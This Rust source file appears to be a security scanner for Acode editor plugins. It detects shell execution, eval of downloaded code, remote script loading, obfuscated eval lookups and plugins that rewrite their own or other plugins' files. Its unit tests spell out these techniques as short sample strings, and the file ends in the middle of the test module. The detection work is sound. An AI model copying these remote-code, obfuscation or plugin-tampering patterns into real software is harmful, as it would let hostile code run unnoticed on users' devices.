fn wrapper_key(resolver: &Resolver<'_>, callee: &Expression<'_>) -> Option<WrapperKey> {
    match callee.get_inner_expression() {
        Expression::Identifier(ident) => resolver.symbol(ident).map(WrapperKey::Function),
        Expression::StaticMemberExpression(member)
            if matches!(
                member.object.get_inner_expression(),
                Expression::ThisExpression(_)
            ) =>
        {
            Some(WrapperKey::Method(member.property.name.to_string()))
        }
        _ => None,
    }
}

impl WrapperCollector<'_, '_, '_> {
    /// Which of the enclosing helper's parameters an expression is.
    fn slot(&self, expr: Option<&Expression<'_>>, frame: &WrapperFrame) -> Slot {
        let Some(expr) = expr else {
            return Slot::Fixed(Box::default());
        };
        match expr.get_inner_expression() {
            Expression::Identifier(ident) => {
                if let Some(symbol) = self.resolver.symbol(ident)
                    && !self.resolver.scoping.symbol_is_mutated(symbol)
                {
                    if let Some(index) = frame.params.iter().position(|p| *p == Some(symbol)) {
                        return Slot::Param(index);
                    }
                    if frame.rest == Some(symbol) {
                        return Slot::Rest(frame.params.len());
                    }
                }
            }
            // `args || []`
            Expression::LogicalExpression(logical) if logical.operator != LogicalOperator::And => {
                if let slot @ (Slot::Param(_) | Slot::Rest(_)) =
                    self.slot(Some(&logical.left), frame)
                {
                    return slot;
                }
            }
            _ => {}
        }
        Slot::Fixed(Box::new(self.resolver.arg_info(expr)))
    }

    fn native_args(&self, expr: Option<&Expression<'_>>, frame: &WrapperFrame) -> NativeArgs {
        match expr.map(Expression::get_inner_expression) {
            Some(Expression::CallExpression(call))
                if self.resolver.resolve(&call.callee).as_deref() == Some("JSON.stringify") =>
            {
                let inner = call.arguments.first().and_then(Argument::as_expression);
                self.native_args(inner, frame)
            }
            Some(Expression::ArrayExpression(array)) if array.elements.len() <= 8 => {
                // `[...args]` is the list itself.
                if let [ArrayExpressionElement::SpreadElement(spread)] = array.elements.as_slice() {
                    return NativeArgs::List(self.slot(Some(&spread.argument), frame));
                }
                NativeArgs::Items(
                    array
                        .elements
                        .iter()
                        .map(|element| self.slot(element.as_expression(), frame))
                        .collect(),
                )
            }
            _ => NativeArgs::List(self.slot(expr, frame)),
        }
    }

    /// Records a bridge call that passes on parameters of the helper it is in.
    fn native_call(&mut self, call: &CallExpression<'_>) {
        let Some([service, action, args]) = self
            .resolver
            .resolve(&call.callee)
            .and_then(|path| native_call_parts(&path, call))
        else {
            return;
        };
        let passed = |slot: &Slot| !matches!(slot, Slot::Fixed(_));
        let found = self.frames.iter().rev().find_map(|frame| {
            let owner = frame.owner.as_ref()?;
            let helper = NativeHelper {
                service: self.slot(service, frame),
                action: self.slot(action, frame),
                args: self.native_args(args, frame),
            };
            let uses_params = passed(&helper.service)
                || passed(&helper.action)
                || match &helper.args {
                    NativeArgs::List(slot) => passed(slot),
                    NativeArgs::Items(items) => items.iter().any(passed),
                };
            uses_params.then(|| (owner.clone(), helper))
        });
        if let Some((owner, helper)) = found {
            // A helper that isn't kept is graded by the call inside it.
            let kept = self.kept_bytes + helper.text_bytes();
            if kept <= MAX_KEPT_BYTES {
                self.kept_bytes = kept;
                self.native.push((owner, helper, call.span.start));
            }
        }
    }

    fn enter(&mut self, span_start: u32, params: &FormalParameters<'_>) {
        let rest = params
            .rest
            .as_ref()
            .and_then(|rest| match &rest.rest.argument {
                BindingPattern::BindingIdentifier(binding) => binding.symbol_id.get(),
                _ => None,
            });
        let params = params
            .items
            .iter()
            .map(|param| match &param.pattern {
                BindingPattern::BindingIdentifier(binding) => binding.symbol_id.get(),
                _ => None,
            })
            .collect();
        self.frames.push(WrapperFrame {
            owner: self.owners.get(&span_start).cloned(),
            params,
            rest,
        });
    }

    fn own(&mut self, expr: &Expression<'_>, key: WrapperKey) {
        if matches!(
            expr.get_inner_expression(),
            Expression::ArrowFunctionExpression(_) | Expression::FunctionExpression(_)
        ) {
            self.owners
                .insert(expr.get_inner_expression().span().start, key);
        }
    }
}

impl<'a> Visit<'a> for WrapperCollector<'_, '_, '_> {
    fn visit_variable_declarator(&mut self, it: &VariableDeclarator<'a>) {
        if let (BindingPattern::BindingIdentifier(binding), Some(init)) = (&it.id, &it.init)
            && let Some(symbol) = binding.symbol_id.get()
        {
            self.own(init, WrapperKey::Function(symbol));
        }
        walk::walk_variable_declarator(self, it);
    }

    fn visit_method_definition(&mut self, it: &MethodDefinition<'a>) {
        if let Some(name) = it.key.static_name() {
            *self
                .uses
                .method_definitions
                .entry(name.to_string())
                .or_default() += 1;
            self.owners
                .insert(it.value.span.start, WrapperKey::Method(name.to_string()));
        }
        walk::walk_method_definition(self, it);
    }

    fn visit_property_definition(&mut self, it: &PropertyDefinition<'a>) {
        if let (Some(name), Some(value)) = (it.key.static_name(), &it.value) {
            *self
                .uses
                .method_definitions
                .entry(name.to_string())
                .or_default() += 1;
            self.own(value, WrapperKey::Method(name.to_string()));
        }
        walk::walk_property_definition(self, it);
    }

    fn visit_object_property(&mut self, it: &ObjectProperty<'a>) {
        if let Some(name) = it.key.static_name() {
            *self
                .uses
                .method_definitions
                .entry(name.to_string())
                .or_default() += 1;
            self.own(&it.value, WrapperKey::Method(name.to_string()));
        }
        walk::walk_object_property(self, it);
    }

    fn visit_function(&mut self, it: &Function<'a>, flags: ScopeFlags) {
        if let Some(symbol) = it.id.as_ref().and_then(|id| id.symbol_id.get()) {
            self.owners
                .entry(it.span.start)
                .or_insert(WrapperKey::Function(symbol));
        }
        self.enter(it.span.start, &it.params);
        walk::walk_function(self, it, flags);
        self.frames.pop();
    }

    fn visit_arrow_function_expression(&mut self, it: &ArrowFunctionExpression<'a>) {
        self.enter(it.span.start, &it.params);
        walk::walk_arrow_function_expression(self, it);
        self.frames.pop();
    }

    fn visit_call_expression(&mut self, it: &CallExpression<'a>) {
        self.native_call(it);
        let key = wrapper_key(self.resolver, &it.callee);
        match &key {
            Some(WrapperKey::Function(symbol)) => {
                *self.uses.function_calls.entry(*symbol).or_default() += 1;
            }
            Some(WrapperKey::Method(name)) => {
                *self.uses.method_calls.entry(name.clone()).or_default() += 1;
            }
            None => {}
        }

        // (sink, which argument of this call is the command, its index in the sink)
        let target = self
            .resolver
            .resolve(&it.callee)
            .and_then(|path| shell_sink(&path).map(|index| (path, index, index)))
            .or_else(|| {
                let (wrapper, _) = self.known.get(key.as_ref()?)?;
                Some((wrapper.sink.clone(), wrapper.param, wrapper.sink_index))
            });
        // The sink may sit in a callback inside the helper
        // (`new Promise(res => Executor.start(cmd, …))`): the command is still
        // the helper's parameter, so look outward for the frame that owns it.
        if let Some((sink, index, sink_index)) = target
            && let Some(Expression::Identifier(ident)) = it
                .arguments
                .get(index)
                .and_then(Argument::as_expression)
                .map(Expression::get_inner_expression)
            && let Some(symbol) = self.resolver.symbol(ident)
            && let Some((frame, param)) = self.frames.iter().rev().find_map(|frame| {
                frame
                    .params
                    .iter()
                    .position(|p| *p == Some(symbol))
                    .map(|param| (frame, param))
            })
            && let Some(owner) = &frame.owner
            && !self.resolver.scoping.symbol_is_mutated(symbol)
        {
            self.new.push((
                owner.clone(),
                Wrapper {
                    param,
                    sink,
                    sink_index,
                },
                it.span.start,
            ));
        }
        walk::walk_call_expression(self, it);
    }

    fn visit_static_member_expression(&mut self, it: &StaticMemberExpression<'a>) {
        *self
            .uses
            .member_mentions
            .entry(it.property.name.to_string())
            .or_default() += 1;
        walk::walk_static_member_expression(self, it);
    }

    fn visit_string_literal(&mut self, it: &StringLiteral<'a>) {
        if it.value.len() < 64 {
            *self
                .uses
                .string_mentions
                .entry(it.value.to_string())
                .or_default() += 1;
        }
    }
}

struct Scanner<'c, 'a, 'r, 's> {
    ctx: &'c mut RuleContext<'a>,
    resolver: &'r Resolver<'s>,
    remote_callback_depth: usize,
    /// Span of the plain assignment target being visited, already classified
    /// together with its value.
    classified_target: Option<Span>,
}

impl Scanner<'_, '_, '_, '_> {
    fn callee_path(&self, callee: &Expression<'_>) -> String {
        if let Some(path) = self.resolver.resolve(callee) {
            return path;
        }
        match callee.get_inner_expression() {
            Expression::StaticMemberExpression(member) => {
                let name = member.property.name.as_str();
                let object = member.object.get_inner_expression();
                let indirect_constructor = name == "constructor"
                    && (matches!(
                        object,
                        Expression::FunctionExpression(_) | Expression::ArrowFunctionExpression(_)
                    ) || matches!(object, Expression::StaticMemberExpression(inner) if inner.property.name.as_str() == "constructor"));
                if indirect_constructor {
                    "$indirect_function_constructor".to_string()
                } else {
                    format!("$unknown.{name}")
                }
            }
            _ => "$unknown".to_string(),
        }
    }

    /// `fetch(url).then(r => r.text()).then(code => eval(code))`
    fn is_then_on_remote(&self, call: &CallExpression<'_>) -> bool {
        let Expression::StaticMemberExpression(member) = call.callee.get_inner_expression() else {
            return false;
        };
        member.property.name.as_str() == "then" && self.resolver.probe(&member.object).remote
    }

    /// `f.call(t, a)`, `f.apply(t, [a])`, `f.bind(t)(a)`, `Reflect.apply(f, t, [a])`
    /// and `Reflect.construct(f, [a])` all call `f` with `a`.
    fn unwrap_indirect_call(
        &self,
        path: &str,
        call: &CallExpression<'_>,
        args: &[Arg],
    ) -> Option<(String, Vec<Arg>)> {
        let reflect_list = match path {
            "Reflect.apply" => Some(2),
            "Reflect.construct" => Some(1),
            _ => None,
        };
        if let Some(index) = reflect_list {
            let target = args.first()?.path.clone()?;
            return Some((target, self.array_args(call.arguments.get(index))));
        }
        if let Some(target) = path.strip_suffix(".call") {
            return Some((target.to_string(), args.iter().skip(1).cloned().collect()));
        }
        if let Some(target) = path.strip_suffix(".apply") {
            return Some((target.to_string(), self.array_args(call.arguments.get(1))));
        }
        let target = path.strip_suffix(".bind()")?;
        Some((target.to_string(), args.to_vec()))
    }

    /// Arguments passed as one array. An array that isn't a literal still
    /// carries its taint, as a single unknown argument.
    fn array_args(&self, argument: Option<&Argument<'_>>) -> Vec<Arg> {
        let Some(expr) = argument.and_then(Argument::as_expression) else {
            return Vec::new();
        };
        match expr.get_inner_expression() {
            Expression::ArrayExpression(array) => array
                .elements
                .iter()
                .map(|element| {
                    element
                        .as_expression()
                        .map(|expr| self.resolver.arg_info(expr))
                        .unwrap_or_default()
                })
                .collect(),
            _ => vec![Arg {
                value: None,
                approx: None,
                field: None,
                ..self.resolver.arg_info(expr)
            }],
        }
    }

    /// Notes links of plugin.json that are handed to something instead of only
    /// being stored. Only the links are kept: code can pass far more text around
    /// than its own size.
    fn note_used_links(&mut self, args: &[Arg]) {
        if self.ctx.links.is_empty() {
            return;
        }
        for arg in args {
            let texts = arg.text().into_iter().chain(arg.field.as_deref());
            for text in texts.chain(arg.variants.iter().map(String::as_str)) {
                for link in self.ctx.links {
                    if rules::same_page(link, text) {
                        self.ctx.facts.used_links.insert(link.clone());
                    }
                }
            }
            self.note_used_links(&arg.elements);
        }
    }

    fn global_name(&self, ident: &IdentifierReference<'_>) -> Option<String> {
        self.resolver
            .symbol(ident)
            .is_none()
            .then(|| ident.name.to_string())
    }

    /// An assignment whose value can't be matched to its target.
    fn classify_pattern_target(&mut self, span: Span, target: Option<String>) {
        if let Some(target) = target {
            rules::classify_tamper_target(self.ctx, span, &target, "assigns");
            rules::classify_location_write(self.ctx, span, &target, &Arg::default());
        }
    }

    /// Runs `visit` for code that is only reached when `names` don't exist.
    fn with_missing(&mut self, names: Vec<String>, visit: impl FnOnce(&mut Self)) {
        let before = self.ctx.missing_globals.len();
        self.ctx.missing_globals.extend(names);
        visit(self);
        self.ctx.missing_globals.truncate(before);
    }

    /// Visits a function, as code of another page when it is only ever
    /// turned into text for one.
    fn in_own_page(
        &mut self,
        function: Option<SymbolId>,
        span: Span,
        visit: impl FnOnce(&mut Self),
    ) {
        let before = self.ctx.own_page;
        if function.is_some_and(|symbol| self.resolver.serialized.contains(&symbol)) {
            self.ctx.own_page = Some(span);
        }
        visit(self);
        self.ctx.own_page = before;
    }

    fn classify(&mut self, path: &str, span: Span, args: &[Arg]) {
        self.classify_via(path, span, args, false);
    }

    fn classify_via(&mut self, path: &str, span: Span, args: &[Arg], via_helper: bool) {
        rules::classify_call(
            self.ctx,
            &Call {
                path,
                span,
                args,
                in_remote_callback: self.remote_callback_depth > 0,
                via_helper,
            },
        );
    }

    fn classify_assignment(&mut self, span: Span, target: &str, value: &Expression<'_>) {
        // `editor.completers = [...editor.completers, mine]` is how plugins add
        // autocomplete to the old editor.
        if target == "editorManager.editor.completers"
            && let Expression::ArrayExpression(array) = value.get_inner_expression()
            && array.elements.iter().any(|element| {
                matches!(element, ArrayExpressionElement::SpreadElement(spread)
                    if self.resolver.is_list_from(&spread.argument, target))
            })
        {
            let finding = self.ctx.finding(
                "tampering.editor_manager",
                Severity::Low,
                Category::Tampering,
                Some(span),
                "Adds to the editor's autocomplete list, starting from the existing one",
                format!("extends {target}"),
            );
            self.ctx.push(finding.keyed(format!("{target}:extends")));
            return;
        }
        rules::classify_tamper_target(self.ctx, span, target, "assigns");
        if target == "location" || target.starts_with("location.") {
            let info = self.resolver.arg_info(value);
            rules::classify_location_write(self.ctx, span, target, &info);
            return;
        }

        let Some((element, property)) = target
            .strip_prefix("$element:")
            .and_then(|rest| rest.split_once('.'))
        else {
            return;
        };
        let info = self.resolver.arg_info(value);
        if element == "form" && property == "action" {
            rules::classify_form_action(self.ctx, span, info.text());
            return;
        }
        if element == "iframe" && property == "src" {
            rules::classify_frame(self.ctx, span, info.text());
            return;
        }
        if element != "script" {
            return;
        }
        match property {
            "src" => {
                if info.text().is_some_and(rules::is_remote_url) {
                    self.ctx.add(
                        "dynamic.remote_script",
                        Severity::High,
                        Category::DynamicCode,
                        Some(span),
                        "Loads a <script> from a remote URL (code reviewers never see)",
                        info.text().unwrap_or_default(),
                    );
                }
            }
            "text" | "textContent" | "innerHTML" | "innerText" => {
                let (id, severity, message) = if info.remote || self.remote_callback_depth > 0 {
                    (
                        "dynamic.remote_code",
                        Severity::Critical,
                        "Runs downloaded code through an inline <script>",
                    )
                } else if info.decoded {
                    (
                        "dynamic.decoded_exec",
                        Severity::High,
                        "Runs decoded text through an inline <script>",
                    )
                } else if let Some(code) = &info.value {
                    rules::classify_code_string(self.ctx, span, code);
                    return;
                } else {
                    (
                        "dynamic.inline_script",
                        Severity::Medium,
                        "Fills an inline <script> with code built at runtime",
                    )
                };
                let evidence = self.ctx.snippet(span);
                self.ctx.add(
                    id,
                    severity,
                    Category::DynamicCode,
                    Some(span),
                    message,
                    evidence,
                );
            }
            _ => {}
        }
    }
}

impl<'a> Visit<'a> for Scanner<'_, '_, '_, '_> {
    fn visit_call_expression(&mut self, it: &CallExpression<'a>) {
        let path = self.callee_path(&it.callee);
        let args: Vec<Arg> = it
            .arguments
            .iter()
            .map(|argument| self.resolver.argument_info(argument))
            .collect();
        self.note_used_links(&args);
        if self.resolver.covered.contains(&it.span.start) {
            // A sink inside a helper whose every call was graded on its own.
        } else if let Some(wrapper) =
            wrapper_key(self.resolver, &it.callee).and_then(|key| self.resolver.wrappers.get(&key))
        {
            let mut sink_args = vec![Arg::default(); wrapper.sink_index + 1];
            sink_args[wrapper.sink_index] = args.get(wrapper.param).cloned().unwrap_or_default();
            let sink = wrapper.sink.clone();
            self.classify_via(&sink, it.span, &sink_args, true);
        } else {
            match self.unwrap_indirect_call(&path, it, &args) {
                Some((target, target_args)) => self.classify(&target, it.span, &target_args),
                None => self.classify(&path, it.span, &args),
            }
        }

        if let Some(helpers) = wrapper_key(self.resolver, &it.callee)
            .and_then(|key| self.resolver.native_helpers.get(&key))
        {
            for helper in helpers {
                self.classify_via("cordova.exec", it.span, &helper.exec_args(&args), true);
            }
        }

        let remote_then = self.is_then_on_remote(it);
        if remote_then {
            // `.then(eval)` / `.then(Function)`
            for arg in &args {
                if matches!(arg.path.as_deref(), Some("eval" | "Function")) {
                    let remote = Arg {
                        remote: true,
                        ..Arg::default()
                    };
                    self.classify(arg.path.as_deref().unwrap_or("eval"), it.span, &[remote]);
                }
            }
            self.remote_callback_depth += 1;
        }
        walk::walk_call_expression(self, it);
        if remote_then {
            self.remote_callback_depth -= 1;
        }
    }

    fn visit_if_statement(&mut self, it: &IfStatement<'a>) {
        self.visit_expression(&it.test);
        let missing = self.resolver.missing_when(&it.test, true);
        self.with_missing(missing, |scanner| scanner.visit_statement(&it.consequent));
        if let Some(alternate) = &it.alternate {
            let missing = self.resolver.missing_when(&it.test, false);
            self.with_missing(missing, |scanner| scanner.visit_statement(alternate));
        }
    }

    fn visit_conditional_expression(&mut self, it: &ConditionalExpression<'a>) {
        self.visit_expression(&it.test);
        let missing = self.resolver.missing_when(&it.test, true);
        self.with_missing(missing, |scanner| scanner.visit_expression(&it.consequent));
        let missing = self.resolver.missing_when(&it.test, false);
        self.with_missing(missing, |scanner| scanner.visit_expression(&it.alternate));
    }

    fn visit_logical_expression(&mut self, it: &LogicalExpression<'a>) {
        self.visit_expression(&it.left);
        let reached_when = it.operator == LogicalOperator::And;
        let missing = self.resolver.missing_when(&it.left, reached_when);
        self.with_missing(missing, |scanner| scanner.visit_expression(&it.right));
    }

    /// `if (window.fetch) return;` guards the rest of the function.
    fn visit_function_body(&mut self, it: &FunctionBody<'a>) {
        let before = self.ctx.missing_globals.len();
        for statement in &it.statements {
            self.visit_statement(statement);
            if let Statement::IfStatement(check) = statement
                && check.alternate.is_none()
                && always_returns(&check.consequent)
            {
                let missing = self.resolver.missing_when(&check.test, false);
                self.ctx.missing_globals.extend(missing);
            }
        }
        self.ctx.missing_globals.truncate(before);
    }

    fn visit_function(&mut self, it: &Function<'a>, flags: ScopeFlags) {
        let symbol = it.id.as_ref().and_then(|id| id.symbol_id.get());
        self.in_own_page(symbol, it.span, |scanner| {
            walk::walk_function(scanner, it, flags);
        });
    }

    fn visit_variable_declarator(&mut self, it: &VariableDeclarator<'a>) {
        let symbol = match (
            &it.id,
            it.init.as_ref().map(Expression::get_inner_expression),
        ) {
            (
                BindingPattern::BindingIdentifier(binding),
                Some(Expression::ArrowFunctionExpression(_) | Expression::FunctionExpression(_)),
            ) => binding.symbol_id.get(),
            _ => None,
        };
        self.in_own_page(symbol, it.span, |scanner| {
            walk::walk_variable_declarator(scanner, it);
        });
    }

    fn visit_unary_expression(&mut self, it: &UnaryExpression<'a>) {
        if it.operator == UnaryOperator::Delete
            && let Some(target) = self.resolver.resolve(&it.argument)
        {
            rules::classify_tamper_target(self.ctx, it.span, &target, "deletes");
        }
        walk::walk_unary_expression(self, it);
    }

    fn visit_new_expression(&mut self, it: &NewExpression<'a>) {
        let path = self.callee_path(&it.callee);
        let args: Vec<Arg> = it
            .arguments
            .iter()
            .map(|argument| self.resolver.argument_info(argument))
            .collect();
        self.note_used_links(&args);
        self.classify(&path, it.span, &args);
        walk::walk_new_expression(self, it);
    }

    fn visit_import_expression(&mut self, it: &ImportExpression<'a>) {
        let source = self.resolver.arg_info(&it.source);
        rules::classify_import(self.ctx, it.span, Some(&source));
        walk::walk_import_expression(self, it);
    }

    fn visit_assignment_expression(&mut self, it: &AssignmentExpression<'a>) {
        let value = self.resolver.arg_info(&it.right);
        self.note_used_links(&[value]);
        let target = match &it.left {
            AssignmentTarget::AssignmentTargetIdentifier(ident) => {
                if self.resolver.symbol(ident).is_none() {
                    Some(ident.name.to_string())
                } else {
                    None
                }
            }
            other => other
                .as_member_expression()
                .and_then(|member| self.resolver.member_path(member)),
        };
        let script_element = target
            .as_deref()
            .is_some_and(|target| target.starts_with("$element:script."));
        if let Some(target) = target {
            // `x ||= y`, `x ??= y`, and `x = x || y` only fill in a missing `x`.
            let fills_missing = match it.operator {
                AssignmentOperator::LogicalOr | AssignmentOperator::LogicalNullish => true,
                _ => matches!(
                    it.right.get_inner_expression(),
                    Expression::LogicalExpression(logical)
                        if logical.operator != LogicalOperator::And
                            && self.resolver.direct_global(&logical.left).as_ref() == Some(&target)
                ),
            };
            let missing = if fills_missing {
                vec![target.clone()]
            } else {
                Vec::new()
            };
            self.with_missing(missing, |scanner| {
                scanner.classify_assignment(it.span, &target, &it.right);
            });
        }
        if let Some(target) = it.left.as_simple_assignment_target() {
            self.classified_target = Some(target.span());
        }
        // HTML sinks are usually on local elements the resolver can't name,
        // so they are matched by property alone.
        if !script_element
            && let Some(sink @ ("innerHTML" | "outerHTML" | "srcdoc")) = it
                .left
                .as_member_expression()
                .and_then(|member| member.static_property_name())
        {
            let html = self.resolver.arg_info(&it.right);
            rules::classify_html_sink(
                self.ctx,
                it.span,
                sink,
                &html,
                self.remote_callback_depth > 0,
            );
        }
        walk::walk_assignment_expression(self, it);
    }

    /// Targets inside a pattern or a loop head: `[window.fetch] = [f]`,
    /// `({ f: window.fetch } = o)`, `for (window.fetch of [f])`.
    fn visit_simple_assignment_target(&mut self, it: &SimpleAssignmentTarget<'a>) {
        if self.classified_target != Some(it.span()) {
            let target = match it {
                SimpleAssignmentTarget::AssignmentTargetIdentifier(ident) => {
                    self.global_name(ident)
                }
                other => other
                    .as_member_expression()
                    .and_then(|member| self.resolver.member_path(member)),
            };
            self.classify_pattern_target(it.span(), target);
        }
        walk::walk_simple_assignment_target(self, it);
    }

    /// `({ fetch } = o)` assigns the global `fetch`.
    fn visit_assignment_target_property_identifier(
        &mut self,
        it: &AssignmentTargetPropertyIdentifier<'a>,
    ) {
        let target = self.global_name(&it.binding);
        self.classify_pattern_target(it.span, target);
        walk::walk_assignment_target_property_identifier(self, it);
    }

    fn visit_identifier_reference(&mut self, it: &IdentifierReference<'a>) {
        if self.resolver.symbol(it).is_none() {
            rules::classify_reference(self.ctx, it.name.as_str(), it.span);
        }
    }

    fn visit_member_expression(&mut self, it: &MemberExpression<'a>) {
        if let Some(path) = self.resolver.member_path(it) {
            rules::classify_reference(self.ctx, &path, it.span());
        }
        walk::walk_member_expression(self, it);
    }

    fn visit_string_literal(&mut self, it: &StringLiteral<'a>) {
        rules::classify_string(self.ctx, it.value.as_str(), it.span);
    }

    fn visit_template_literal(&mut self, it: &TemplateLiteral<'a>) {
        for quasi in &it.quasis {
            let text = quasi.value.cooked.unwrap_or(quasi.value.raw);
            rules::classify_string(self.ctx, text.as_str(), quasi.span);
        }
        walk::walk_template_literal(self, it);
    }

    fn visit_array_expression(&mut self, it: &ArrayExpression<'a>) {
        let total = it.elements.len();
        if total > 40 {
            let hex_like = it
                .elements
                .iter()
                .filter(|element| is_hex_like(element))
                .count();
            rules::classify_hex_array(self.ctx, it.span, total, hex_like);
        }
        walk::walk_array_expression(self, it);
    }
}

fn always_returns(statement: &Statement<'_>) -> bool {
    match statement {
        Statement::ReturnStatement(_) => true,
        Statement::BlockStatement(block) => block.body.last().is_some_and(always_returns),
        _ => false,
    }
}

fn is_hex_like(element: &ArrayExpressionElement<'_>) -> bool {
    match element {
        ArrayExpressionElement::NumericLiteral(number) => number
            .raw
            .as_ref()
            .is_some_and(|raw| raw.as_str().starts_with("0x") || raw.as_str().starts_with("0X")),
        ArrayExpressionElement::StringLiteral(string) => {
            let value = string.value.as_str();
            value.len() > 2
                && value.starts_with("0x")
                && value[2..].chars().all(|ch| ch.is_ascii_hexdigit())
        }
        _ => false,
    }
}

/// Blanks everything outside inline `<script>` blocks so spans and line
/// numbers still point into the original HTML file. Returns the JS view and
/// any remote `<script src>` URLs.
pub fn html_scripts(html: &str) -> (String, Vec<String>) {
    let lower = html.to_ascii_lowercase();
    let mut js: Vec<u8> = html
        .bytes()
        .map(|byte| if byte == b'\n' { b'\n' } else { b' ' })
        .collect();
    let mut remote = Vec::new();
    let mut index = 0;
    while let Some(offset) = lower[index..].find("<script") {
        let tag_start = index + offset;
        let Some(tag_len) = lower[tag_start..].find('>') else {
            break;
        };
        let tag_end = tag_start + tag_len + 1;
        let tag = &html[tag_start..tag_end];
        if let Some(src) = attribute(tag, "src")
            && rules::is_remote_url(&src)
        {
            remote.push(src);
        }
        let Some(close) = lower[tag_end..].find("</script") else {
            break;
        };
        let body_end = tag_end + close;
        js[tag_end..body_end].copy_from_slice(&html.as_bytes()[tag_end..body_end]);
        index = body_end;
    }
    (String::from_utf8(js).unwrap_or_default(), remote)
}

fn attribute(tag: &str, name: &str) -> Option<String> {
    let lower = tag.to_ascii_lowercase();
    let start = lower.find(&format!("{name}="))? + name.len() + 1;
    let rest = &tag[start..];
    let value = match rest.chars().next()? {
        quote @ ('"' | '\'') => rest[1..].split(quote).next()?,
        _ => rest
            .split(|ch: char| ch.is_whitespace() || ch == '>')
            .next()?,
    };
    Some(value.to_string())
}

#[cfg(test)]
mod tests {
    use super::*;

    fn findings(source: &str) -> Vec<(String, Severity)> {
        findings_for(source, Some("com.example.test"))
    }

    fn findings_for(source: &str, plugin_id: Option<&str>) -> Vec<(String, Severity)> {
        let mut ctx = RuleContext::new("main.js", source, plugin_id);
        analyze(&mut ctx);
        ctx.findings
            .into_iter()
            .map(|finding| (finding.id, finding.severity))
            .collect()
    }

    fn ids(source: &str) -> Vec<String> {
        findings(source).into_iter().map(|(id, _)| id).collect()
    }

    fn has(source: &str, id: &str) -> bool {
        ids(source).iter().any(|found| found == id)
    }

    #[test]
    fn local_names_do_not_match_globals() {
        assert!(!has(
            "function f(system){ system.requestPermission('x') }",
            "native.permission_request"
        ));
        assert!(!has(
            "const fetch = () => 1; fetch('https://a.b')",
            "network.fetch"
        ));
        assert!(!has(
            "function g(e){ e.read(); e.copy(); e.delete(); e.moveTo() }",
            "filesystem.write"
        ));
        assert!(has(
            "system.requestPermission('android.permission.CAMERA')",
            "native.permission_request"
        ));
    }

    #[test]
    fn resolves_window_prefix_and_aliases() {
        assert!(has("window.Executor.execute('ls')", "shell.exec"));
        assert!(has(
            "const w = window; w.Executor.execute('ls')",
            "shell.exec"
        ));
        assert!(has(
            "const { Executor: E } = window; E.execute('ls')",
            "shell.exec"
        ));
        assert!(has(
            "const fs = acode.require('fs'); fs(url).writeFile('x')",
            "filesystem.write"
        ));
        assert!(has(
            "const t = acode.require('Terminal')",
            "shell.terminal_module"
        ));
    }

    #[test]
    fn folds_constant_strings() {
        assert!(has("window['ev' + 'al'](x)", "dynamic.eval"));
        assert!(has("window[atob('ZXZhbA==')](x)", "dynamic.eval"));
        assert!(has(
            "globalThis[String.fromCharCode(101,118,97,108)](x)",
            "dynamic.eval"
        ));
        assert!(has("window[['e','v','a','l'].join('')](x)", "dynamic.eval"));
        assert!(has(
            "window['lave'.split('').reverse().join('')](x)",
            "dynamic.eval"
        ));
        assert!(has("const n = 'eval'; window[n](x)", "dynamic.eval"));
    }

    #[test]
    fn ignores_bundler_global_lookup() {
        assert!(!has(
            "var g = Function('return this')()",
            "dynamic.function_constructor"
        ));
        assert!(!has(
            "var g = new Function('return this')()",
            "dynamic.function_constructor"
        ));
    }

    #[test]
    fn grades_code_execution_by_source() {
        let sev = |source: &str| {
            findings(source)
                .into_iter()
                .filter(|(id, _)| id.starts_with("dynamic."))
                .map(|(_, severity)| severity)
                .max()
        };
        assert_eq!(sev("eval(userCode)"), Some(Severity::Medium));
        assert_eq!(sev("eval(atob(payload))"), Some(Severity::High));
        assert_eq!(
            sev("const s = atob(p); new Function(s)()"),
            Some(Severity::High)
        );
        assert_eq!(
            sev(
                "async function f(){ const r = await fetch(u); const c = await r.text(); eval(c) }"
            ),
            Some(Severity::Critical)
        );
        assert_eq!(
            sev("fetch(u).then(r => r.text()).then(c => eval(c))"),
            Some(Severity::Critical)
        );
        assert_eq!(
            sev("fetch(u).then(r => r.text()).then(eval)"),
            Some(Severity::Critical)
        );
        assert_eq!(
            sev("x.onload = () => eval(x.responseText)"),
            Some(Severity::Critical)
        );
    }

    #[test]
    fn follows_call_apply_bind_and_reflect() {
        assert!(has("eval.call(null, code)", "dynamic.eval"));
        assert!(has("eval.apply(null, [code])", "dynamic.eval"));
        assert!(has(
            "const run = eval.bind(null); run(code)",
            "dynamic.eval"
        ));
        assert!(has("Reflect.apply(eval, null, [code])", "dynamic.eval"));
        assert!(has(
            "Reflect.construct(Function, [code])",
            "dynamic.function_constructor"
        ));
        assert!(has("Executor.execute.call(Executor, 'ls')", "shell.exec"));
        assert!(has(
            "const ex = window.Executor.execute; ex.apply(null, ['ls'])",
            "shell.exec"
        ));
        assert!(has(
            "fetch(u).then(r => r.text()).then(c => eval.call(null, c))",
            "dynamic.remote_code"
        ));
        // The first argument of `call` is `this`, not the code.
        assert!(!has("eval.call('not code')", "dynamic.eval"));
    }

    fn severity_of(source: &str, id: &str) -> Option<Severity> {
        findings(source)
            .into_iter()
            .filter(|(found, _)| found == id)
            .map(|(_, severity)| severity)
            .max()
    }

    #[test]
    fn flags_plugins_that_rewrite_their_own_code() {
        let id = "tampering.self_modify";
        assert_eq!(
            severity_of(
                "fsOperation(Url.join(PLUGIN_DIR, 'com.example.test', 'main.js')).writeFile(code)",
                id
            ),
            Some(Severity::Critical)
        );
        assert_eq!(
            severity_of(
                "acode.setPluginInit('com.example.test', (baseUrl) => fsOperation(baseUrl + 'plugin.json').writeFile(json))",
                id
            ),
            Some(Severity::Critical)
        );
        assert_eq!(
            severity_of(
                "fetch(u).then(r => r.text()).then(c => acode.fsOperation(`${this.baseUrl}chunk.js`).writeFile(c))",
                id
            ),
            Some(Severity::Critical)
        );
        assert_eq!(
            severity_of(
                "const fs = acode.require('fs'); fs(CACHE_STORAGE).createFile('stage.js', data)",
                id
            ),
            Some(Severity::High)
        );
        assert_eq!(
            severity_of(
                "fsOperation(this.baseUrl + 'data.txt').renameTo('x.js')",
                id
            ),
            Some(Severity::High)
        );
        // Settings files in the plugin folder and scripts in user projects are fine.
        assert!(!has(
            "fsOperation(this.baseUrl + 'settings.json').writeFile(json)",
            id
        ));
        assert!(!has(
            "fsOperation(projectDir).createFile('index.js', tpl)",
            id
        ));
        // Another plugin's folder is a different, existing rule.
        assert!(has(
            "fsOperation(Url.join(PLUGIN_DIR, 'victim', 'main.js')).writeFile(code)",
            "tampering.plugin_files"
        ));
    }

    #[test]
